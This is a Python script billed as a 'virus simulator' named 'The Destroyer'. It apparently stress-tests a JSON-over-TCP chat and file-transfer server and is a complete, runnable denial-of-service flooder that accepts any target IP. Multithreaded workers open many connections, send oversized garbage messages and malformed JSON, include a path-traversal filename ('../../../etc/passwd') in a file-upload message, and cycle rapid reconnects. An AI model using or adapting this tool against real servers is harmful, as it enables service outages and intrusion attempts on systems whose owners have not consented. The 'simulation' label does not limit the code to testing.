"""
Virus Simulator 3: DDoS FLOODER — "The Destroyer"

Simulates a Distributed Denial of Service attack that:
- Opens multiple simultaneous TCP connections
- Sends malformed/garbage JSON payloads
- Rapid connect/disconnect cycles
- Sends oversized chat messages (10KB+ per message)
- Attempts to overwhelm the server's event loop

Usage:
    python simulate_virus_ddos.py --target <server_ip> [--duration 60] [--connections 20]
"""

import socket
import json
import time
import os
import sys
import argparse
import random
import string
import threading
from concurrent.futures import ThreadPoolExecutor


def generate_garbage_payload(size: int = 10240) -> str:
    """Generate a large garbage string."""
    return ''.join(random.choices(string.ascii_letters + string.digits + '!@#$%^&*', k=size))


def send_json_raw(sock: socket.socket, data: str):
    """Send raw string data."""
    try:
        sock.sendall((data + '\n').encode('utf-8'))
    except Exception:
        pass


class DDoSWorker:
    """Single DDoS connection worker."""
    
    def __init__(self, worker_id: int, target_ip: str, port: int):
        self.id = worker_id
        self.target_ip = target_ip
        self.port = port
        self.sock = None
        self.messages_sent = 0
        self.bytes_sent = 0
        self.connections_made = 0
        self.running = False
    
    def connect(self) -> bool:
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(5)
            self.sock.connect((self.target_ip, self.port))
            self.connections_made += 1
            return True
        except Exception:
            return False
    
    def disconnect(self):
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass
            self.sock = None
    
    def attack_oversized_messages(self):
        """Send extremely large chat messages."""
        for _ in range(random.randint(5, 20)):
            if not self.running:
                break
            msg = generate_garbage_payload(random.randint(5000, 50000))
            data = json.dumps({
                'type': 'chat',
                'text': msg,
                'sender': f'ddos_worker_{self.id}'
            })
            send_json_raw(self.sock, data)
            self.messages_sent += 1
            self.bytes_sent += len(data)
            time.sleep(random.uniform(0.001, 0.01))
    
    def attack_malformed_json(self):
        """Send garbage that breaks JSON parsers."""
        malformed_payloads = [
            '{"type":"chat","text":"' + 'A' * 100000 + '"}\n',
            '{{{{"type": null, "data": [' + ','.join(['null'] * 10000) + ']}}}}\n',
            '\x00\x01\x02\x03\x04\x05\n',
            '{"type":"file_chunk","id":"fake","data":"' + 'x' * 50000 + '"}\n',
            'GET / HTTP/1.1\r\nHost: evil\r\n\r\n',
            json.dumps({'type': 'key_exchange', 'publicKey': 'fake' * 1000}) + '\n',
            json.dumps({'type': 'file_start', 'filename': '../../../etc/passwd', 'size': 999999}) + '\n',
        ]
        
        for payload in malformed_payloads:
            if not self.running:
                break
            send_json_raw(self.sock, payload)
            self.messages_sent += 1
            self.bytes_sent += len(payload)
    
    def attack_rapid_reconnect(self):
        """Rapidly connect and disconnect."""
        for _ in range(random.randint(10, 30)):
            if not self.running:
                break
            self.disconnect()
            time.sleep(random.uniform(0.05, 0.2))
            if self.connect():
                # Send one message then immediately disconnect
                data = json.dumps({
                    'type': 'chat',
                    'text': f'ping_{random.randint(0, 99999)}'
                })
                send_json_raw(self.sock, data)
                self.messages_sent += 1
            time.sleep(random.uniform(0.01, 0.1))
    
    def run(self, duration: float):
        """Execute a random mix of attack patterns."""
        self.running = True
        start = time.time()
        
        if not self.connect():
            return
        
        attacks = [
            self.attack_oversized_messages,
            self.attack_malformed_json,
            self.attack_rapid_reconnect
        ]
        
        while (time.time() - start) < duration and self.running:
            attack = random.choice(attacks)
            try:
                attack()
            except BrokenPipeError:
                # Server killed our connection — try reconnecting
                if not self.connect():
                    break
            except Exception:
                if not self.connect():
                    break
            time.sleep(random.uniform(0.1, 0.5))
        
        self.disconnect()
    
    def stop(self):
        self.running = False


def run_ddos(target_ip: str, port: int = 5001, duration: int = 60, num_connections: int = 20):
    """
    Execute the DDoS flood simulation.
    
    Launches multiple worker threads that simultaneously:
    - Flood with oversized messages
    - Send malformed JSON
    - Rapidly connect/disconnect
    """
    print(f"\n{'='*60}")
    print(f"  💥 DDoS FLOODER — 'The Destroyer'")
    print(f"  Target: {target_ip}:{port}")
    print(f"  Duration: {duration}s")
    print(f"  Concurrent connections: {num_connections}")
    print(f"{'='*60}\n")
    
    workers = [DDoSWorker(i, target_ip, port) for i in range(num_connections)]
    
    print(f"[DDoS] Launching {num_connections} attack workers...")
    
    start_time = time.time()
    
    with ThreadPoolExecutor(max_workers=num_connections) as executor:
        futures = [executor.submit(w.run, duration) for w in workers]
        
        # Progress monitoring
        try:
            while (time.time() - start_time) < duration:
                time.sleep(5)
                total_msgs = sum(w.messages_sent for w in workers)
                total_bytes = sum(w.bytes_sent for w in workers)
                total_conns = sum(w.connections_made for w in workers)
                elapsed = time.time() - start_time
                
                print(f"[DDoS] {elapsed:.0f}s | Messages: {total_msgs:,} | "
                      f"Data: {total_bytes/1024/1024:.1f} MB | "
                      f"Connections: {total_conns} | "
                      f"Rate: {total_msgs/max(elapsed,1):.0f} msg/s")
        except KeyboardInterrupt:
            print("\n[DDoS] Stopping workers...")
            for w in workers:
                w.stop()
        
        # Wait for workers to finish
        for f in futures:
            try:
                f.result(timeout=5)
            except Exception:
                pass
    
    elapsed = time.time() - start_time
    total_msgs = sum(w.messages_sent for w in workers)
    total_bytes = sum(w.bytes_sent for w in workers)
    total_conns = sum(w.connections_made for w in workers)
    
    print(f"\n[DDoS] Simulation complete:")
    print(f"  Total messages:    {total_msgs:,}")
    print(f"  Total data sent:   {total_bytes/1024/1024:.1f} MB")
    print(f"  Total connections: {total_conns}")
    print(f"  Duration:          {elapsed:.1f}s")
    print(f"  Avg rate:          {total_msgs/max(elapsed,1):.0f} msg/s")


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='DDoS Flooder Simulator')
    parser.add_argument('--target', required=True, help='Target server IP')
    parser.add_argument('--port', type=int, default=5001, help='Target port')
    parser.add_argument('--duration', type=int, default=60, help='Attack duration in seconds')
    parser.add_argument('--connections', type=int, default=20, help='Concurrent connections')
    
    args = parser.parse_args()
    run_ddos(args.target, args.port, args.duration, args.connections)
